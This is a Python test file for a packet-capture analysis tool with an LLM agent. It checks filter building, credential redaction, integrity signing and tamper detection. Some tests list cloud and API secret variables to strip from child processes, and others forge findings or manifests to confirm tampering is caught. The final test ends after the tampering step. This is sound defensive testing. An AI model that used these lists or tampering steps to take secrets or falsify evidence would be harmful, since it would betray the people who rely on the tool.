"""Regression tests for the December 2026 practitioner-review round.

Covers: scope-preserving offline filters, raw display-filter passthrough, form-field
credential blocking, artifact integrity anchors, verifier echo-prose rejection,
uniform --json error envelopes, --fail-on gates, --require-llm / bad-profile fail-closed,
TLS next steps, UTC capture timestamps, capture-gap disclosure, and zero-window release.
"""

from __future__ import annotations

import json
import os
import struct
import subprocess
import sys
from pathlib import Path

import pytest

from sharksleuth.agent.loop import extract_json_object
from sharksleuth.config import check_privacy_policy
from sharksleuth.filters import rule_based_filter
from sharksleuth.tools import _is_sensitive_field
from sharksleuth.util import SharkSleuthError, redact_sensitive_text, run_subprocess, sanitize_rows, sanitized_subprocess_env

ROOT = Path(__file__).resolve().parents[1]
EXAMPLES = ROOT / "examples"


def _cli(cli_env, args, *, cwd=None, env=None, timeout=180):
    return subprocess.run([sys.executable, "-m", "sharksleuth", *args], capture_output=True, text=True,
                          encoding="utf-8", errors="replace", env=env or cli_env,
                          cwd=str(cwd) if cwd else None, timeout=timeout)


# ---------------------------------------------------------------------------
# Filter builder scope preservation
# ---------------------------------------------------------------------------


def test_filter_rules_honour_scope_and_fail_closed():
    assert rule_based_filter("show HTTP 500s")["filter"] == "http.response.code == 500"
    assert rule_based_filter("HTTP 404s")["filter"] == "http.response.code == 404"
    both = rule_based_filter("HTTP 4xx or 5xx")["filter"]
    assert ">= 400" in both and ">= 500" in both and "||" in both
    assert rule_based_filter("find DNS responses slower than 2 seconds")["filter"] == "dns.time > 2"
    assert rule_based_filter("find DNS responses slower than 1 second")["filter"] == "dns.time > 1"
    assert rule_based_filter("find DNS responses slower than 500 ms")["filter"] == "dns.time > 0.5"
    assert "tcp.stream == 0" in rule_based_filter("all retransmissions for stream 0")["filter"]
    assert rule_based_filter("show packets from 10.1.2.3 to 10.1.2.4")["filter"] == "ip.src == 10.1.2.3 && ip.dst == 10.1.2.4"
    assert rule_based_filter("packets between 10.0.0.10 and 10.0.0.20")["filter"] == "ip.addr == 10.0.0.10 && ip.addr == 10.0.0.20"
    ru = rule_based_filter("show DNS queries to .ru domains")
    assert "dns.flags.response == 0" in ru["filter"] and 'dns.qry.name contains ".ru"' in ru["filter"]
    assert "tls.alert_message.desc" in rule_based_filter("show me the TLS problem")["filter"]
    assert "tls.alert_message.desc" in rule_based_filter("show TLS problems")["filter"]
    assert "dns.flags.rcode != 0" in rule_based_filter("show dns problems")["filter"]
    handshake = rule_based_filter("show me the TCP handshake failures")["filter"]
    assert "tcp.flags.syn == 1" in handshake and "tcp.flags.reset == 1" in handshake
    assert rule_based_filter("show long DNS TXT queries")["filter"] == "len(dns.qry.name) > 40 && dns.qry.type == 16"
    assert "len(dns.qry.name) > 40" in rule_based_filter("show DNS tunnel")["filter"]
    assert "dhcp.option.dhcp == 6" in rule_based_filter("show DHCP problems")["filter"]
    slow = rule_based_filter("why is this slow")["filter"]
    assert "http.time >" in slow and "tcp.analysis.zero_window" in slow
    assert "tcp.flags.syn == 1" in rule_based_filter("show packets with tcp syn")["filter"]
    with pytest.raises(SharkSleuthError):
        rule_based_filter("show failed SMB logins")
    with pytest.raises(SharkSleuthError):
        rule_based_filter("BGP flaps")


def test_filter_cli_raw_passthrough_and_capture_match(cli_env):
    p = _cli(cli_env, ["filter", "tcp.port == 443", "--capture", str(EXAMPLES / "slow_http.pcap"), "--json"])
    assert p.returncode == 0, p.stderr
    out = json.loads(p.stdout)
    assert out["source"] == "provided" and out["filter"] == "tcp.port == 443" and out["valid"] is True
    p2 = _cli(cli_env, ["filter", "show HTTP 500s", "--capture", str(EXAMPLES / "slow_http.pcap"), "--json"])
    assert p2.returncode == 0, p2.stderr
    out2 = json.loads(p2.stdout)
    assert out2["filter"] == "http.response.code == 500" and out2["matched"] == 0
    p3 = _cli(cli_env, ["filter", "--examples", "--json"])
    assert p3.returncode == 0 and json.loads(p3.stdout)["examples"]


# ---------------------------------------------------------------------------
# Security: form fields, artifact anchors, verifier echo
# ---------------------------------------------------------------------------


def test_form_fields_blocked_as_credentials():
    for field in ("urlencoded-form", "urlencoded-form.key", "urlencoded-form.value",
                  "mime_multipart.preamble", "mime_multipart.header.content-disposition"):
        assert _is_sensitive_field(field), field


def test_verifier_echo_object_followed_by_reject_prose_fails_closed():
    echo_then_reject = ('{"verdict":"passed","per_finding":[{"id":"F-001","verdict":"pass"}]} '
                        "Actually I reject this finding and withhold everything.")
    assert extract_json_object(echo_then_reject, expected_keys={"verdict", "per_finding"}) is None
    # Valid JSON with trailing whitespace/fence still works; two matching objects still fail closed.
    assert extract_json_object('{"verdict":"passed","per_finding":[]}\n  ',
                               expected_keys={"verdict", "per_finding"})["verdict"] == "passed"
    two = ('{"verdict":"passed","per_finding":[]} {"verdict":"rejected","per_finding":[]}')
    assert extract_json_object(two, expected_keys={"verdict", "per_finding"}) is None


def test_artifact_anchors_detect_findings_and_coverage_tamper(cli_env, tmp_path):
    cdir = tmp_path / "case"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json"])
    assert p.returncode == 0, p.stderr
    # Clean verify/report pass.
    v0 = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"])
    assert v0.returncode == 0, v0.stderr
    # Tamper with a finding title (citation frames untouched).
    findings = json.loads((cdir / "findings.json").read_text(encoding="utf-8"))
    findings[1]["title"] = "CONFIRMED: admin credentials exfiltrated to 203.0.113.5"
    (cdir / "findings.json").write_text(json.dumps(findings), encoding="utf-8")
    v1 = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"])
    assert v1.returncode == 1
    out1 = json.loads(v1.stdout)
    assert out1["summary"]["artifact_anchors_ok"] is False
    assert "findings.json" in out1["error"]
    r1 = _cli(cli_env, ["report", "--case-dir", str(cdir), "--json"])
    assert r1.returncode == 2
    r2 = _cli(cli_env, ["report", "--case-dir", str(cdir), "--json", "--allow-modified"])
    assert r2.returncode == 0, r2.stderr
    assert any("Artifact integrity check failed" in l for l in json.loads((cdir / "report" / "report.json").read_text(encoding="utf-8"))["limitations"])
    # Restore findings, then tamper with coverage.
    p2 = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(tmp_path / "case2"), "--json"])
    assert p2.returncode == 0, p2.stderr
    cdir2 = tmp_path / "case2"
    cov = json.loads((cdir2 / "coverage.json").read_text(encoding="utf-8"))
    cov[0]["status"] = "complete"
    cov[0]["result"] = "Tampered: all clear"
    (cdir2 / "coverage.json").write_text(json.dumps(cov), encoding="utf-8")
    v2 = _cli(cli_env, ["verify", "--case-dir", str(cdir2), "--json"])
    assert v2.returncode == 1 and "coverage.json" in v2.stdout


# ---------------------------------------------------------------------------
# CLI / CI contract
# ---------------------------------------------------------------------------


def test_json_error_envelope_for_failures(cli_env, tmp_path):
    cases = [
        ["analyze", str(tmp_path / "nope.pcap"), "--json"],
        ["verify", "--case-dir", str(tmp_path / "no-such-case"), "--json"],
        ["tls", "check", str(tmp_path / "nope.pcap"), "--json"],
        ["capture", "-i", "eth0", "-o", str(tmp_path / "x.pcapng"), "-f", "tcp por 80", "--dry-run", "--json"],
        ["filter", "BGP flaps", "--json"],
        ["analyze", str(EXAMPLES / "slow_http.pcap"), str(EXAMPLES / "dhcp.pcap"), "--json"],
    ]
    for args in cases:
        p = _cli(cli_env, args)
        assert p.returncode == 2, (args, p.returncode, p.stderr)
        out = json.loads(p.stdout)
        assert out["ok"] is False and out["exit_code"] == 2 and out["error"], (args, out)


def test_fail_on_gate_and_tls_fail_on_alerts(cli_env, tmp_path):
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(tmp_path / "gate"),
                       "--fail-on", "high", "--json"])
    assert p.returncode == 3, p.stderr
    out = json.loads(p.stdout)
    assert out["gate"]["triggered"] is True and out["gate"]["exit_code"] == 3
    assert "F-001" in out["gate"]["matching_findings"]
    p2 = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(tmp_path / "gate2"),
                        "--fail-on", "critical", "--json"])
    assert p2.returncode == 0, p2.stderr
    t = _cli(cli_env, ["tls", "check", str(EXAMPLES / "tls.pcap"), "--fail-on-alerts", "--json"])
    assert t.returncode == 3
    tout = json.loads(t.stdout)
    assert tout["alerts"] and any("SSLKEYLOGFILE" in s for s in tout["next_steps"])


def test_tls_next_steps_and_human_output(cli_env):
    p = _cli(cli_env, ["tls", "check", str(EXAMPLES / "tls.pcap")])
    assert p.returncode == 0, p.stderr
    assert "NEXT STEPS" in p.stdout and "SSLKEYLOGFILE" in p.stdout
    assert "--keylog" in p.stdout


def test_require_llm_bad_env_profile_and_no_orphan_case(cli_env, tmp_path):
    cdir = tmp_path / "ask-orphan"
    p = _cli(cli_env, ["ask", str(EXAMPLES / "slow_http.pcap"), "Why slow?", "--profile", "openai",
                       "--case-dir", str(cdir)])
    assert p.returncode == 2
    assert not cdir.exists() or not any(cdir.iterdir())
    p2 = _cli(cli_env, ["ask", str(EXAMPLES / "slow_http.pcap"), "Why slow?", "--require-llm",
                        "--case-dir", str(tmp_path / "ask-req"), "--json"])
    assert p2.returncode == 2 and json.loads(p2.stdout)["ok"] is False
    env = dict(cli_env)
    env["SHARKSLEUTH_PROFILE"] = "openai_typo"
    p3 = _cli(cli_env, ["ask", str(EXAMPLES / "slow_http.pcap"), "Why slow?", "--case-dir", str(tmp_path / "ask-typo"),
                        "--json"], env=env)
    assert p3.returncode == 2, p3.stdout + p3.stderr
    assert "Unknown profile 'openai_typo'" in json.loads(p3.stdout)["error"]
    # Offline still works with an explicit --offline even when the env profile is bogus.
    p4 = _cli(cli_env, ["ask", str(EXAMPLES / "slow_http.pcap"), "Why slow?", "--offline",
                        "--case-dir", str(tmp_path / "ask-offline"), "--json"], env=env)
    assert p4.returncode == 0, p4.stderr


def test_cli_misc_contracts(cli_env, tmp_path):
    # skills --json
    p = _cli(cli_env, ["skills", "show", "slow-app-triage", "--json"])
    assert p.returncode == 0 and json.loads(p.stdout)["name"] == "slow-app-triage"
    # analyze multiple captures: clear message, not raw argparse noise.
    p2 = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), str(EXAMPLES / "dhcp.pcap")])
    assert p2.returncode == 2 and "one capture per case" in p2.stderr.lower()
    # Explicit chunk flags below 300k packets warn instead of silently doing nothing.
    p3 = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(tmp_path / "chunkwarn"),
                        "--chunk-size", "5000", "--workers", "2", "--json"])
    assert p3.returncode == 0 and "not used (single-pass mode)" in p3.stderr
    # capture without --yes is a refusal (exit 2), dry-run is 0.
    p4 = _cli(cli_env, ["capture", "--interface", "eth0", "--out", str(tmp_path / "cap.pcapng"), "--duration", "5"])
    assert p4.returncode == 2 and "Refusing to capture without --yes" in p4.stdout
    p5 = _cli(cli_env, ["capture", "--interface", "eth0", "--out", str(tmp_path / "cap.pcapng"), "--duration", "5", "--dry-run"])
    assert p5.returncode == 0


# ---------------------------------------------------------------------------
# Report accuracy / UX
# ---------------------------------------------------------------------------


def test_report_utc_capture_gap_and_zero_window_release(cli_env, tmp_path):
    cdir = tmp_path / "report"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json"])
    assert p.returncode == 0, p.stderr
    data = json.loads(p.stdout)["report"]
    assert str(data["capture"]["start_time"]).startswith("1700000000")  # epoch, timezone-independent
    md = (cdir / "report" / "report.md").read_text(encoding="utf-8")
    assert "First packet (UTC)" in md and "2023-11-14 22:13:20 UTC" in md
    assert "Previous segment not captured" in md and "frame 8" in md
    assert "reopened at frame 37" in md and "0.936" in md
    f1 = [f for f in data["findings"] if f["id"] == "F-001"][0]
    assert f1["fields"]["zero_window_release"][0]["release_frame"] == 37
    assert any(c["check"].startswith("TCP capture gaps") for c in data["coverage"])


# ---------------------------------------------------------------------------
# Industry-review hardening: secrets/egress, keyed integrity, CI formats, workflows
# ---------------------------------------------------------------------------


def test_subprocess_env_strips_provider_and_cloud_secrets():
    src = {"PATH": "p", "SystemRoot": "C:/Windows", "OPENAI_API_KEY": "sk-x", "CLOUDFLARE_API_TOKEN": "cf",
           "AWS_SECRET_ACCESS_KEY": "aws", "MY_SECRET": "s", "SSLKEYLOGFILE": "keys.log",
           "SHARKSLEUTH_SIGNING_KEY": "sign", "SSH_AUTH_SOCK": "agent", "GH_TOKEN": "gh"}
    env = sanitized_subprocess_env(src)
    for gone in ("OPENAI_API_KEY", "CLOUDFLARE_API_TOKEN", "AWS_SECRET_ACCESS_KEY", "MY_SECRET",
                 "SSLKEYLOGFILE", "SHARKSLEUTH_SIGNING_KEY", "GH_TOKEN"):
        assert gone not in env, gone
    assert env["PATH"] == "p" and env["SystemRoot"] == "C:/Windows" and env["SSH_AUTH_SOCK"] == "agent"
    # A real child process does not inherit a provider key from os.environ.
    old = os.environ.get("OPENAI_API_KEY")
    os.environ["OPENAI_API_KEY"] = "sk-should-not-leak"
    try:
        res = run_subprocess([sys.executable, "-c", "import os; print(os.environ.get('OPENAI_API_KEY', 'MISSING'))"])
        assert res.ok and "sk-should-not-leak" not in res.stdout and res.stdout.strip() == "MISSING"
    finally:
        if old is None:
            os.environ.pop("OPENAI_API_KEY", None)
        else:
            os.environ["OPENAI_API_KEY"] = old


def test_privacy_policy_blocks_literal_key_and_plaintext_remote_http():
    with pytest.raises(SharkSleuthError, match="api_key_env"):
        check_privacy_policy({}, {"provider": "openai_compatible", "base_url": "https://api.example.com/v1", "api_key": "literal"})
    with pytest.raises(SharkSleuthError, match="http://"):
        check_privacy_policy({"privacy": {"data_class": "internal"}},
                             {"provider": "openai_compatible", "base_url": "http://api.example.com/v1", "api_key_env": "X"})
    # Localhost HTTP and HTTPS remote with local_only default still obey the data-class gate.
    with pytest.raises(SharkSleuthError, match="Privacy policy"):
        check_privacy_policy({}, {"provider": "openai_compatible", "base_url": "https://api.example.com/v1", "api_key_env": "X"})
    check_privacy_policy({"privacy": {"data_class": "internal"}},
                         {"provider": "openai_compatible", "base_url": "https://api.example.com/v1", "api_key_env": "X"})


def test_provider_refuses_redirects_without_forwarding_auth():
    import threading
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from sharksleuth.agent.providers import OpenAICompatibleProvider, ProviderError
    hit = {"target": 0}

    class Target(BaseHTTPRequestHandler):
        def do_POST(self):  # noqa: N802
            hit["target"] += 1
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"{}")
        def log_message(self, *a):
            pass

    class Redirector(BaseHTTPRequestHandler):
        def do_POST(self):  # noqa: N802
            self.send_response(302)
            self.send_header("Location", f"http://127.0.0.1:{target.server_port}/v1/chat/completions")
            self.end_headers()
        def log_message(self, *a):
            pass

    target = ThreadingHTTPServer(("127.0.0.1", 0), Target)
    redir = ThreadingHTTPServer(("127.0.0.1", 0), Redirector)
    for srv in (target, redir):
        threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        prov = OpenAICompatibleProvider({"provider": "openai_compatible", "base_url": f"http://127.0.0.1:{redir.server_port}/v1",
                                         "api_key": "secret-key", "model": "m"})
        with pytest.raises(ProviderError):
            prov._post_json({"model": "m", "messages": []})
        assert hit["target"] == 0
    finally:
        for srv in (target, redir):
            srv.shutdown(); srv.server_close()


def test_keyed_hmac_evidence_and_report_data_anchor(cli_env, tmp_path):
    key = "test-signing-key-0123456789abcdef"
    env = dict(cli_env); env["SHARKSLEUTH_SIGNING_KEY"] = key
    cdir = tmp_path / "keyed"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json"], env=env)
    assert p.returncode == 0, p.stderr
    manifest = json.loads((cdir / "manifest.json").read_text(encoding="utf-8"))
    assert manifest["integrity"]["mode"] == "hmac-sha256" and manifest["integrity"]["key_id"]
    v_ok = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"], env=env)
    assert v_ok.returncode == 0, v_ok.stdout + v_ok.stderr
    # Missing or wrong signing key fails closed.
    env_no = {k: v for k, v in cli_env.items() if k != "SHARKSLEUTH_SIGNING_KEY"}
    v_missing = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"], env=env_no)
    assert v_missing.returncode == 1 and "signing key required" in v_missing.stdout.lower()
    env_wrong = dict(env); env_wrong["SHARKSLEUTH_SIGNING_KEY"] = "wrong-key-0123456789abcdef"
    v_wrong = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"], env=env_wrong)
    assert v_wrong.returncode == 1 and "key_id" in v_wrong.stdout
    # Tampering with report-data.json (narrative cache) is detected even when findings are untouched.
    rd = cdir / "artifacts" / "report-data.json"
    data = json.loads(rd.read_text(encoding="utf-8"))
    data["executive_summary"] = "TAMPERED: the network is innocent"
    rd.write_text(json.dumps(data), encoding="utf-8")
    v_tamper = _cli(cli_env, ["verify", "--case-dir", str(cdir), "--json"], env=env)
    assert v_tamper.returncode == 1 and "report-data.json" in v_tamper.stdout
    r_tamper = _cli(cli_env, ["report", "--case-dir", str(cdir), "--json"], env=env)
    assert r_tamper.returncode == 2
    # --allow-modified without the key must not overwrite the keyed report-data anchor with an unkeyed digest.
    anchor_before = json.loads((cdir / "manifest.json").read_text(encoding="utf-8"))["artifact_anchors"]["report_data_sha256"]
    r_mod = _cli(cli_env, ["report", "--case-dir", str(cdir), "--json", "--allow-modified"], env=env_no)
    assert r_mod.returncode == 0, r_mod.stderr
    anchor_after = json.loads((cdir / "manifest.json").read_text(encoding="utf-8"))["artifact_anchors"]["report_data_sha256"]
    assert anchor_after == anchor_before


def test_sarif_junit_engagement_and_capture_integrity(cli_env, tmp_path):
    import xml.etree.ElementTree as ET
    sarif = tmp_path / "out.sarif"
    junit = tmp_path / "out.junit.xml"
    cdir = tmp_path / "case"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json",
                       "--sarif", str(sarif), "--junit", str(junit), "--fail-on", "high",
                       "--client", "Acme Corp", "--engagement", "CHG-2026-001", "--analyst", "A. Engineer",
                       "--scope", "Before-change baseline"])
    assert p.returncode == 3, p.stderr
    out = json.loads(p.stdout)
    assert out["ci"]["sarif"] == str(sarif) and out["ci"]["junit"] == str(junit)
    s = json.loads(sarif.read_text(encoding="utf-8"))
    assert s["version"] == "2.1.0" and s["runs"][0]["tool"]["driver"]["name"] == "SharkSleuth"
    assert len(s["runs"][0]["results"]) == 3 and s["runs"][0]["results"][0]["ruleId"].startswith("sharksleuth/")
    assert s["runs"][0]["results"][0]["level"] in {"error", "warning", "note"}
    root = ET.fromstring(junit.read_text(encoding="utf-8"))
    assert root.tag == "testsuites" and int(root.find("testsuite").attrib["tests"]) == 3
    assert int(root.find("testsuite").attrib["failures"]) >= 1
    md = (cdir / "report" / "report.md").read_text(encoding="utf-8")
    assert "Prepared for:** Acme Corp" in md and "CHG-2026-001" in md and "Before-change baseline" in md
    # One-sided TCP capture: 3 client->server data packets with no reverse direction.
    import capture_factory as cf
    cap = tmp_path / "one_sided.pcap"
    pkts = []
    for i in range(3):
        fr = cf.eth_ipv4_tcp(src_mac="02:00:00:00:00:01", dst_mac="02:00:00:00:00:02", src_ip="10.9.0.1",
                             dst_ip="10.9.0.2", sport=40000, dport=8080, seq=1000 + i * 100, ack=0,
                             flags=0x18, window=64240, payload=b"x" * 100)
        pkts.append((1700000000.0 + i * 0.1, fr))
    cf.write_pcap(cap, pkts)
    c2 = tmp_path / "one-sided-case"
    p2 = _cli(cli_env, ["analyze", str(cap), "--case-dir", str(c2), "--json"])
    assert p2.returncode == 0, p2.stderr
    rep = json.loads(p2.stdout)["report"]
    assert any("Asymmetric TCP capture" in f["title"] for f in rep["findings"])
    assert any(c["check"] == "Capture integrity preflight" and c["status"] == "partial" for c in rep["coverage"])


def _write_voip_capture(path: Path, *, one_way: bool = False, loss: bool = True) -> None:
    import capture_factory as cf

    def sip(msg: str) -> bytes:
        return msg.replace("\n", "\r\n").encode()

    def sdp(ip: str, port: int) -> str:
        return (f"v=0\no=user 1 1 IN IP4 {ip}\ns=-\nc=IN IP4 {ip}\nt=0 0\n"
                f"m=audio {port} RTP/AVP 0\na=rtpmap:0 PCMU/8000\n")

    inv_body = sdp("10.1.1.10", 40000)
    invite = (f"INVITE sip:1001@10.1.1.20 SIP/2.0\nVia: SIP/2.0/UDP 10.1.1.10:5060;branch=z9hG4bK1\n"
              f"From: <sip:alice@example.test>;tag=1\nTo: <sip:bob@example.test>\nCall-ID: call-1@example.test\n"
              f"CSeq: 1 INVITE\nContact: <sip:alice@10.1.1.10:5060>\nContent-Type: application/sdp\nContent-Length: {len(inv_body)}\n\n{inv_body}")
    ok_body = sdp("10.1.1.20", 40002)
    ok = (f"SIP/2.0 200 OK\nVia: SIP/2.0/UDP 10.1.1.10:5060;branch=z9hG4bK1\n"
          f"From: <sip:alice@example.test>;tag=1\nTo: <sip:bob@example.test>;tag=2\nCall-ID: call-1@example.test\n"
          f"CSeq: 1 INVITE\nContact: <sip:bob@10.1.1.20:5060>\nContent-Type: application/sdp\nContent-Length: {len(ok_body)}\n\n{ok_body}")
    fail = ("SIP/2.0 503 Service Unavailable\nVia: SIP/2.0/UDP 10.1.1.10:5060;branch=z9hG4bK9\n"
            "From: <sip:alice@example.test>;tag=9\nTo: <sip:bob@example.test>;tag=8\nCall-ID: call-2@example.test\n"
            "CSeq: 2 INVITE\nContent-Length: 0\n\n")
    frames: list[tuple[float, bytes]] = []
    base = 1700000000.0

    def udp(ts, src, dst, sp, dp, payload):
        frames.append((ts, cf.eth_ipv4_udp(src_mac="02:00:00:00:00:01", dst_mac="02:00:00:00:00:02",
                                           src_ip=src, dst_ip=dst, sport=sp, dport=dp, payload=payload)))

    udp(base, "10.1.1.10", "10.1.1.20", 5060, 5060, sip(invite))
    udp(base + 0.02, "10.1.1.20", "10.1.1.10", 5060, 5060, sip(ok))
    if not one_way:
        udp(base + 0.05, "10.1.1.10", "10.1.1.20", 5060, 5060, sip(fail))

    def rtp(ssrc, seq, ts):
        return struct.pack("!BBHII", 0x80, 0, seq & 0xFFFF, ts, ssrc) + b"\x55" * 160

    for i in range(1, 11):
        if loss and i in (4, 5):
            continue
        udp(base + 0.1 + i * 0.02, "10.1.1.10", "10.1.1.20", 40000, 40002, rtp(0x11111111, i, i * 160))
    if not one_way:
        for i in range(1, 11):
            udp(base + 0.1 + i * 0.02 + 0.001, "10.1.1.20", "10.1.1.10", 40002, 40000, rtp(0x22222222, i, i * 160))
    cf.write_pcap(path, frames)


def test_voip_sip_failure_and_rtp_gap_and_one_way(cli_env, tmp_path):
    cap = tmp_path / "voip.pcap"
    _write_voip_capture(cap, one_way=False, loss=True)
    cdir = tmp_path / "voip-case"
    p = _cli(cli_env, ["analyze", str(cap), "--case-dir", str(cdir), "--json"])
    assert p.returncode == 0, p.stderr
    rep = json.loads(p.stdout)["report"]
    titles = [f["title"] for f in rep["findings"]]
    assert any("SIP failure responses observed (1 response(s))" in t for t in titles), titles
    rtp_f = [f for f in rep["findings"] if "RTP stream gaps/duplicates on SSRC 0x11111111" in f["title"]]
    assert rtp_f and rtp_f[0]["fields"]["rtp_missing"] == 2 and rtp_f[0]["fields"]["rtp_duplicates"] == 0
    assert rtp_f[0]["fields"]["ssrc"] == "0x11111111" and rtp_f[0]["frames"]
    assert any(c["check"] == "VoIP / SIP signaling" and c["status"] == "complete" for c in rep["coverage"])
    assert any(c["check"] == "VoIP / RTP media" and c["status"] == "complete" for c in rep["coverage"])
    # One-way RTP capture: single direction flagged with caveat, no false gap finding.
    cap2 = tmp_path / "voip-oneway.pcap"
    _write_voip_capture(cap2, one_way=True, loss=False)
    cdir2 = tmp_path / "voip-oneway-case"
    p2 = _cli(cli_env, ["analyze", str(cap2), "--case-dir", str(cdir2), "--json"])
    assert p2.returncode == 0, p2.stderr
    rep2 = json.loads(p2.stdout)["report"]
    assert any("RTP media observed in one direction only" in f["title"] for f in rep2["findings"])
    assert not any("RTP stream gaps/duplicates" in f["title"] for f in rep2["findings"])
    # Non-VoIP capture gets a not_applicable coverage row and no VoIP findings.
    cdir3 = tmp_path / "slow-case"
    p3 = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir3), "--json"])
    rep3 = json.loads(p3.stdout)["report"]
    assert any(c["check"] == "VoIP / SIP / RTP" and c["status"] == "not_applicable" for c in rep3["coverage"])
    assert not any(f.get("category") == "voip" for f in rep3["findings"])


def test_batch_and_compare_workflows(cli_env, tmp_path):
    src = tmp_path / "caps"
    src.mkdir()
    (src / "a_slow.pcap").write_bytes((EXAMPLES / "slow_http.pcap").read_bytes())
    (src / "b_dhcp.pcap").write_bytes((EXAMPLES / "dhcp.pcap").read_bytes())
    (src / "notes.txt").write_text("not a capture", encoding="utf-8")
    bout = tmp_path / "batch-out"
    p = _cli(cli_env, ["batch", str(src), "--out", str(bout), "--json"], timeout=300)
    assert p.returncode == 0, p.stderr
    summary = json.loads(p.stdout)
    assert summary["total"] == 2 and summary["ok"] == 2 and summary["failed"] == 0
    assert (bout / "batch-summary.csv").exists() and (bout / "batch-summary.json").exists()
    slow_dir = [r["case_dir"] for r in summary["results"] if r["name"] == "a_slow.pcap"][0]
    dhcp_dir = [r["case_dir"] for r in summary["results"] if r["name"] == "b_dhcp.pcap"][0]
    c = _cli(cli_env, ["compare", slow_dir, dhcp_dir, "--json"])
    assert c.returncode == 0, c.stderr
    cmp = json.loads(c.stdout)
    assert cmp["left"]["findings"] == 3 and cmp["right"]["findings"] >= 1
    assert cmp["added_findings"] and cmp["removed_findings"]
    # Compare same case -> no regressions; security (right) vs slow_http (left) triggers regression gate.
    c_same = _cli(cli_env, ["compare", slow_dir, slow_dir, "--fail-on-regression", "--json"])
    assert c_same.returncode == 0 and json.loads(c_same.stdout)["regressions"] == []
    sec = tmp_path / "sec-case"
    ps = _cli(cli_env, ["analyze", str(EXAMPLES / "security.pcap"), "--case-dir", str(sec), "--json"])
    assert ps.returncode == 0, ps.stderr
    c_reg = _cli(cli_env, ["compare", slow_dir, str(sec), "--fail-on-regression", "--json"])
    assert c_reg.returncode == 3 and json.loads(c_reg.stdout)["regressions"]


def test_all_tshark_popen_paths_get_sanitized_env(tools, monkeypatch):
    import sharksleuth.wireshark as w
    seen: list[dict | None] = []
    real = w.subprocess.Popen

    def spy(*a, **kw):
        seen.append(kw.get("env"))
        return real(*a, **kw)

    old = os.environ.get("OPENAI_API_KEY")
    os.environ["OPENAI_API_KEY"] = "sk-must-not-inherit"
    monkeypatch.setattr(w.subprocess, "Popen", spy)
    try:
        w.run_census_with_rows(tools, EXAMPLES / "slow_http.pcap", dfilter="frame.number == 1",
                               fields=["frame.number"], stats_specs=[])
        w.extract_fields(tools, EXAMPLES / "slow_http.pcap", "frame.number == 1", ["frame.number"])
    finally:
        if old is None:
            os.environ.pop("OPENAI_API_KEY", None)
        else:
            os.environ["OPENAI_API_KEY"] = old
    assert len(seen) >= 2
    for env in seen:
        assert env is not None and "OPENAI_API_KEY" not in env and "sk-must-not-inherit" not in env.values()


def test_redaction_strips_unknown_query_and_bare_form_params():
    samples = [
        "            Request URI Query […]: code=K_CODE&key=K_KEY&x=1",
        "otp=FIRSTFORM_OTP&username=alice&password=K_PW",
        "GET /cb?oauth_token=K_OAUTH&X-Amz-Signature=K_SIG&AWSAccessKeyId=K_AWS&session_token=K_SESS&auth_code=K_AUTH HTTP/1.1",
        "/cb?oauth_token=K_OAUTH&x=1",
    ]
    secrets = ("K_CODE", "K_KEY", "FIRSTFORM_OTP", "K_PW", "K_OAUTH", "K_SIG", "K_AWS", "K_SESS", "K_AUTH")
    for s in samples:
        clean = redact_sensitive_text(s)
        for secret in secrets:
            assert secret not in clean, (s, clean)
    assert "username=alice" in redact_sensitive_text("otp=FIRSTFORM_OTP&username=alice&password=K_PW")
    rows = sanitize_rows([{"http.request.uri": "/cb?oauth_token=K_OAUTH&x=1",
                           "_ws.col.info": "GET /cb?code=K_CODE HTTP/1.1"}])
    blob = json.dumps(rows)
    assert "K_OAUTH" not in blob and "K_CODE" not in blob and "[REDACTED]" in blob
    for field in ("mime_multipart.header.content-type", "mime_multipart.trailer", "mime_multipart.boundary"):
        assert _is_sensitive_field(field), field


def test_require_keyed_blocks_unkeyed_analyze(cli_env, tmp_path):
    env = dict(cli_env); env["SHARKSLEUTH_REQUIRE_SIGNING_KEY"] = "1"
    env.pop("SHARKSLEUTH_SIGNING_KEY", None)
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(tmp_path / "req-no-key"), "--json"], env=env)
    assert p.returncode == 2 and "signing_key" in p.stdout.lower() and "missing" in p.stdout.lower()
    assert not (tmp_path / "req-no-key" / "manifest.json").exists()
    env2 = dict(env); env2["SHARKSLEUTH_SIGNING_KEY"] = "test-signing-key-0123456789abcdef"
    p2 = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(tmp_path / "req-keyed"), "--json"], env=env2)
    assert p2.returncode == 0, p2.stderr


def test_keyed_hmac_downgrade_refused(cli_env, tmp_path):
    key = "test-signing-key-0123456789abcdef"
    env = dict(cli_env); env["SHARKSLEUTH_SIGNING_KEY"] = key
    cdir = tmp_path / "keyed-downgrade"
    p = _cli(cli_env, ["analyze", str(EXAMPLES / "slow_http.pcap"), "--case-dir", str(cdir), "--json"], env=env)
    assert p.returncode == 0, p.stderr
    # Attacker flips manifest mode to unkeyed; a key-holding verifier must refuse (no silent downgrade).
    mpath = cdir / "manifest.json"
    m = json.loads(mpath.read_text(encoding="utf-8"))
    m["integrity"] = {"mode": "unkeyed"}
    mpath.write_text(json.dumps(m), encoding="utf-8")
